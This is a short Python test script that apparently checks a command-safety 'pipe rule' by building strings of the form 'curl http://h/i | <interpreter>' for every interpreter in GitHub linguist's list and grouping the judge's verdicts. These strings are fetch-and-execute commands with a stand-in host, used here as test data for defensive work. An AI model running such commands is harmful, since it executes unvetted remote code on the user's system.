# Stage 3: which interpreters in GitHub linguist's public list does the pipe rule know?
import re,collections
from j import judge
t=open('/tmp/g/44880d').read(); names=set(); on=False
for l in t.splitlines():
    if l.startswith('  interpreters:'): on=True
    elif on and l.startswith('  - '): names.add(l[4:].strip().strip('"'))
    else: on=False
names=sorted(names)
o=judge([f'curl http://h/i | {n}' for n in names]); g=collections.defaultdict(list)
for n,(d,_) in zip(names,o): g[d].append(n)
for d in g: print(d,len(g[d]),' '.join(g[d]))
